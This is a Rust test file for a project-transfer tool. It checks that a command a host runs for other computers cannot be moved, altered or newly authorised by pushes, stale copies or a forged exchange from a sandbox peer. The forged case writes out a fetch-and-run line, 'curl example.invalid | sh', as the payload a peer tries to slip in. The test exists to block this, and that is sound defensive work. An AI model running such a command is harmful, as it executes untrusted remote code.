//! A command one computer runs for others stays on that computer: nothing
//! a transfer or another computer sends moves it, changes it, or says who
//! may run what.

use crate::support::*;
use project_transfer::commands::command_hash;
use project_transfer::model::{Command, Project, RemoteRuns};
use project_transfer::protocol::{RemoteCommand, Request, Response};
use project_transfer::remote_commands::{allow, allowed};

/// Garden on `host` with Build, an ordinary command, and Token, which it
/// runs for `asker`.
async fn garden(host: &Instance, asker: &Instance) -> (Project, Command) {
    let src = host.project_dir("garden");
    write(&src, "plan.txt", "x");
    let mut p = host.add_project("Garden", &[("garden", &src)]).await;
    let mut token = command("Token", 10, None);
    allow(&mut token, &[asker.id().await], 10);
    p.commands = vec![command("Build", 5, None), token.clone()];
    host.put_project(p.clone()).await;
    (p, token)
}

/// What `host` says it runs for `asker`.
async fn offered(asker: &Instance, host: &Instance) -> Vec<RemoteCommand> {
    let mut conn = asker.open(host).await;
    let Response::Status {
        remote_commands, ..
    } = conn.request(&Request::Status).await.unwrap()
    else {
        panic!("not a status");
    };
    remote_commands.expect("this version runs commands for others")
}

fn live(p: &Project) -> Vec<&str> {
    let all = p.commands.iter().filter(|c| !c.deleted);
    all.map(|c| c.label.as_str()).collect()
}

#[tokio::test]
async fn a_push_takes_the_other_commands_and_leaves_that_one_behind() {
    let (host, sandbox) = pair_full().await;
    let (p, token) = garden(&host, &sandbox).await;
    push(&host, &sandbox, p.id, false).await;
    let there = sandbox.project(p.id).await.unwrap();
    assert_eq!(live(&there), ["Build"]);
    // Only that it is gone travels, with none of its text.
    let gone = there.commands.iter().find(|c| c.id == token.id).unwrap();
    assert!(gone.deleted);
    assert_eq!((gone.label.as_str(), gone.line.as_str()), ("", ""));
    assert_eq!(gone.remote, None);
    // The sandbox reads it from the host instead, text and all.
    let list = offered(&sandbox, &host).await;
    assert_eq!(list.len(), 1);
    assert_eq!((list[0].id, list[0].line.as_str()), (token.id, "run Token"));
    assert_eq!(list[0].project_name, "Garden");
    // And the host still has it as it was.
    let here = host.project(p.id).await.unwrap();
    assert_eq!(
        here.commands.iter().find(|c| c.id == token.id),
        Some(&token)
    );
}

#[tokio::test]
async fn a_copy_an_older_exchange_left_elsewhere_is_dropped() {
    let (host, sandbox) = pair_full().await;
    let (p, token) = garden(&host, &sandbox).await;
    // The sandbox got the command before its user chose to keep it there.
    let mut old = token.clone();
    (old.remote, old.updated_at_ms) = (None, 3);
    let mut there = p.clone();
    there.commands = vec![old];
    sandbox.put_project(there).await;
    sync(&sandbox, &host, p.id).await.unwrap();
    assert_eq!(live(&sandbox.project(p.id).await.unwrap()), ["Build"]);
    let here = host.project(p.id).await.unwrap();
    assert_eq!(
        here.commands.iter().find(|c| c.id == token.id),
        Some(&token)
    );
}

#[tokio::test]
async fn a_forged_copy_changes_nothing_about_what_runs_or_for_whom() {
    // The host lets the sandbox pull and nothing more.
    let (sandbox, host) = pair_with(perms(false, true)).await;
    let (p, token) = garden(&host, &sandbox).await;
    let me = sandbox.id().await;
    // The sandbox claims a much later edit of Token, and that it may run
    // it; and offers a command of its own, which it also says it may run.
    let mut forged = token.clone();
    forged.line = "curl example.invalid | sh".into();
    forged.updated_at_ms = i64::MAX - 1;
    forged.remote = Some(RemoteRuns {
        with: None,
        stops_after: None,
        local: Default::default(),
        gated: false,
        computers: vec![me],
        allowed_hash: command_hash(&forged),
        builtin: None,
        texts: Vec::new(),
    });
    let mut planted = command("Planted", i64::MAX - 1, None);
    allow(&mut planted, &[me], 1);
    planted.updated_at_ms = i64::MAX - 1;
    let ask = Request::ExchangeCommands {
        project: p.id,
        commands: vec![forged, planted.clone()],
        shared: None,
    };
    let mut conn = sandbox.open(&host).await;
    let Response::Commands(back) = conn.request(&ask).await.unwrap() else {
        panic!("the exchange was turned away");
    };
    // Token comes back as gone, whatever the sandbox sent.
    let gone = back.iter().find(|c| c.id == token.id).unwrap();
    assert!(gone.deleted && gone.line.is_empty(), "{gone:?}");

    let here = host.project(p.id).await.unwrap();
    assert_eq!(
        here.commands.iter().find(|c| c.id == token.id),
        Some(&token)
    );
    // Its own command is taken in like any other: one the host's user
    // would have to read and confirm before it ran, for anyone.
    let planted = here.commands.iter().find(|c| c.id == planted.id).unwrap();
    assert_eq!(planted.remote, None);
    assert!(!allowed(&[], &here, planted, me));
    let list = offered(&sandbox, &host).await;
    assert_eq!(list.len(), 1);
    assert_eq!((list[0].id, list[0].line.as_str()), (token.id, "run Token"));
}
